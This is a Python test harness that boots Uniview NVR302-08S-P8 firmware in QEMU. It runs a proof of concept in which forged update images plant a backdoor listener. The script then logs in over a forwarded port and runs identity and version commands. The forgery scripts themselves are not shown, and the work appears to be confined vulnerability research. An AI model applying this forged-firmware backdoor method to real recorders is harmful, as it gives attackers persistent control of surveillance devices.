#!/usr/bin/env python3
"""Boot the B11-21 (Uniview NVR302-08S-P8) userland full-system in QEMU and run the PoC.

usage: python3 -I run_vm.py <initramfs.cpio.gz> <out_dir> [timeout_s] [--net]

qemu-system-arm -M virt (Cortex-A7, TCG) + Debian armmp 6.1 kernel; the vendor
rootfs is the initramfs and rdinit execs the firmware's own /sbin/init, so the
vendor rc / initme.sh / server.sh boot the real userland. /b11/poc.sh (guest/poc.sh)
waits for the boot, then runs the vendor updater on original / tampered / forged
images. With --net a virtio NIC is added and guest port 2323 (the listener
planted by the forged rootfs, guest/poc_boot.sh) is forwarded to 127.0.0.1; the
driver logs in over that forwarded port once the guest prints BACKDOOR READY
and stores the transcript in <out_dir>/backdoor_transcript.txt.
One VM at a time; the VM is always terminated on exit.
"""
import datetime
import json
import re
import shlex
import signal
import socket
import subprocess as sp
import sys
import time
from pathlib import Path

args = [a for a in sys.argv[1:] if a != '--net']
net = '--net' in sys.argv
initrd, d = Path(args[0]), Path(args[1])
limit = int(args[2]) if len(args) > 2 else 300
slug = 'NVR302-08S-P8__B11-21'
kernel = Path.home() / 'datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp'
END = (b'=== B11-21 POC END', b'=== B11-21 FORGED-ROOTFS BOOT END')
READY = b'=== B11-21 BACKDOOR READY ==='


def mine():
    return [s for s in sp.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True
                               ).stdout.splitlines() if slug in s and 'run_vm' not in s]


if mine():
    raise SystemExit('a B11-21 VM is already running: %s' % mine())
d.mkdir(parents=True, exist_ok=True)
cmd = ['/usr/bin/qemu-system-arm', '-M', 'virt,highmem=off', '-cpu', 'cortex-a7', '-smp', '2',
       '-accel', 'tcg,thread=multi', '-m', '1024M', '-nodefaults', '-display', 'none',
       '-monitor', 'none', '-no-reboot', '-kernel', str(kernel), '-initrd', str(initrd),
       '-append', 'console=ttyAMA0,115200 rdinit=/b11/bootstrap.sh rootfstype=ramfs panic=-1 loglevel=4',
       '-serial', 'stdio', '-pidfile', str(d / 'qemu.pid')]
if net:
    cmd += ['-netdev', 'user,id=n0,restrict=on,net=192.168.0.0/24,host=192.168.0.2,'
            'hostfwd=tcp:127.0.0.1:0-192.168.0.13:2323',
            '-device', 'virtio-net-device,netdev=n0,mac=52:54:00:11:21:01']
(d / 'argv.txt').write_text(shlex.join(cmd) + '\n')
info = {'start': datetime.datetime.now().astimezone().isoformat(timespec='seconds'), 'pid': None}
console = d / 'console.log'
stop = {'sig': None}


def backdoor(pid):
    """Log in through the forwarded planted listener and store the transcript."""
    ss = sp.run(['ss', '-H', '-lntp'], capture_output=True, text=True).stdout
    ports = [int(m.group(1)) for l in ss.splitlines() if 'pid=%d,' % pid in l
             for m in [re.search(r'127\.0\.0\.1:(\d+)\s', l)] if m]
    if len(ports) != 1:
        return {'error': 'forwarded port not found', 'ss': ss[-400:]}
    info['backdoor_host_port'] = ports[0]
    try:
        sock = socket.create_connection(('127.0.0.1', ports[0]), timeout=5)
    except OSError as e:
        return {'error': 'connect failed: %s' % e}
    sock.settimeout(3)
    time.sleep(2)
    cmds = (b'grep ^Uid /proc/self/status\nuname -r\ncat /.version\n'
            b'ls -l /usr/bin/b11_poc_hook.sh /usr/bin/b11_poc_shell.sh\n'
            b'cat /tmp/B11-21-FORGED-ROOTFS-HOOK\nexit\n')
    buf = b''
    try:
        sock.sendall(cmds)
        end = time.monotonic() + 8
        while time.monotonic() < end:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buf += chunk
    except OSError as e:
        info['backdoor_sock'] = str(e)
    sock.close()
    txt = re.sub(rb'\xff[\xfb\xfd\xfe][\x00-\xff]', b'', buf)     # telnet option negotiation
    txt = re.sub(rb'\xff.', b'', txt, flags=re.S)                  # other IAC
    txt = txt.replace(b'\r\n', b'\n').replace(b'\r', b'').replace(b'\x07', b'')
    (d / 'backdoor_transcript.txt').write_bytes(txt)
    return {'host_port': ports[0], 'sent': cmds.decode(), 'raw_bytes': len(buf),
            'transcript_bytes': len(txt)}


def on_signal(sig, frame):
    raise KeyboardInterrupt()


for s in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT):
    signal.signal(s, on_signal)
with console.open('wb') as so, (d / 'qemu.stderr').open('wb') as se:
    p = sp.Popen(cmd, stdin=sp.DEVNULL, stdout=so, stderr=se)
    info['pid'] = p.pid
    print('qemu pid', p.pid, info['start'], flush=True)
    deadline = time.monotonic() + limit
    try:
        while time.monotonic() < deadline and p.poll() is None:
            time.sleep(1)
            raw = console.read_bytes()
            if net and READY in raw and 'backdoor' not in info:
                info['backdoor'] = backdoor(p.pid)
                print('backdoor', info['backdoor'], flush=True)
            if any(e in raw for e in END):
                info['result'] = 'poc_end'
                try:
                    p.wait(timeout=40)
                except sp.TimeoutExpired:
                    pass
                break
            if b'Kernel panic' in raw:
                info['result'] = 'kernel_panic'
                break
        else:
            info['result'] = 'exited' if p.poll() is not None else 'timeout'
    except KeyboardInterrupt:
        info['result'] = 'interrupted'
    finally:
        if p.poll() is None:
            stop['sig'] = 'SIGTERM'
            p.terminate()
            try:
                p.wait(timeout=10)
            except sp.TimeoutExpired:
                stop['sig'] = 'SIGKILL'
                p.kill()
        info['qemu_exit'] = p.wait()
        info['end'] = datetime.datetime.now().astimezone().isoformat(timespec='seconds')
        info['host_sent'] = stop['sig']
        info['leftover'] = mine()
        (d / 'result.json').write_text(json.dumps(info, indent=1) + '\n')
        print(info, flush=True)
